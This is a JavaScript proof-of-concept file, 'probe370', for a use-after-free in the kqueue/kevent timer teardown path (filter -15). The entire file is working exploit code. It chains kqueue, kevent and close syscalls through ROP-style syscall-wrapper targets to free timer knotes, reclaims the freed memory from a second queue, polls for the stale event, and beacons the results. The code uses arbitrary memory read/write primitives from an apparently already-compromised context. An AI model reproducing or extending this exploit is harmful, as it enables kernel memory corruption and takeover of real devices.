// probe370 — EVFILT -15 teardown UAF, tight variant.
// Difference from probe368/369: arm + close + reclaim all in ONE ROP chain,
// so the freed knotes are reallocated by kevent(kqB) immediately after
// close(kqA), before a lagging taskqueue worker can drain the tail.
//
// R0  kqueue() x2                -> kqA, kqB (pre-created, fds known)
// R1  fill: [M x 99s][K x -1s] in one buffer
//     kevent(kqA, all M+K)       -> arm past-deadline timers last
//     close(kqA)                 -> frees hook+knote, no taskqueue_drain
//     kevent(kqB, first M x 99s) -> reclaim freed knote zone
// R2..R4  non-blocking poll kqB: early event on a 99s knote = stale task
//         ran on a reclaimed knote -> UAF observed.
const SYS = { kqueue: 362, kevent: 363, close: 6 };
const M = 64;      // 99s knotes (reclaim + oracle)
const K = 1900;    // past-deadline knotes (must fit 64 KiB arena)
let ch = 0, evbuf = 0, tsPast = 0, tsLong = 0, zero = 0;
let kqA = -1, kqB = -1, armA = -2, clsA = -2, armB = -2, eptr = 0;
let nev1 = -2, nev2 = -2, nev3 = -2, ident = -1, flags = 0, data = 0;
function poc_prepare() {
  ch = malloc((M + K) * 0x20);
  evbuf = malloc(M * 0x20);
  tsPast = malloc(16); tsLong = malloc(16); zero = malloc(16);
  write64(tsPast, 0xffffffffffffffffn); write64(tsPast + 8, 0n);   // {-1s, 0}
  write64(tsLong, 99n); write64(tsLong + 8, 0n);                   // {99s, 0}
  write64(zero, 0n); write64(zero + 8, 0n);
  globalThis.POC_ROUNDS = 5;
  globalThis.PROBE_OUTPUTS = [];
}
function fillkev(base, count, ident0, ts) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1); // filter = -15 (0xfff1), flags = EV_ADD|EV_ONESHOT
    write32(b + 0xc, 0);
    write64(b + 0x10, ts);
    write64(b + 0x18, 0n);
  }
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueB' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    fillkev(ch, M, 0x7000, tsLong);
    fillkev(ch + M * 0x20, K, 0x1000, tsPast);
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, M + K, 0, 0, 0], tag: 'armA' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'closeA' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqB, ch, M, 0, 0, 0], tag: 'armB' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) return [{ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqB, 0, 0, evbuf, M, zero], tag: 'poll1' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) return [{ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqB, 0, 0, evbuf, M, zero], tag: 'poll2' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqB, 0, 0, evbuf, M, zero], tag: 'poll3' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { kqA = num(v[1]); kqB = num(v[2]); return false; }
  if (R === 1) { armA = num(v[1]); clsA = num(v[2]); armB = num(v[3]); eptr = num(v[4]); return false; }
  const nv = num(v[1]);
  if (R === 2) nev1 = nv; else if (R === 3) nev2 = nv; else nev3 = nv;
  if (nv > 0) {
    try {
      ident = read_uint32(read_memory(evbuf, 4, 'c'), 0);
      flags = read_uint32(read_memory(evbuf + 8, 4, 'c'), 0);
      data = read_uint32(read_memory(evbuf + 0x10, 4, 'c'), 0);
    } catch (x) {}
  }
  return false;
}
function poc_finish() {
  beacon('P370', `kqA=${kqA}|kqB=${kqB}|armA=${armA}|close=${clsA}|armB=${armB}|e=${eptr}|poll=${nev1}/${nev2}/${nev3}|ev=${ident}/${flags}/${data}`);
}
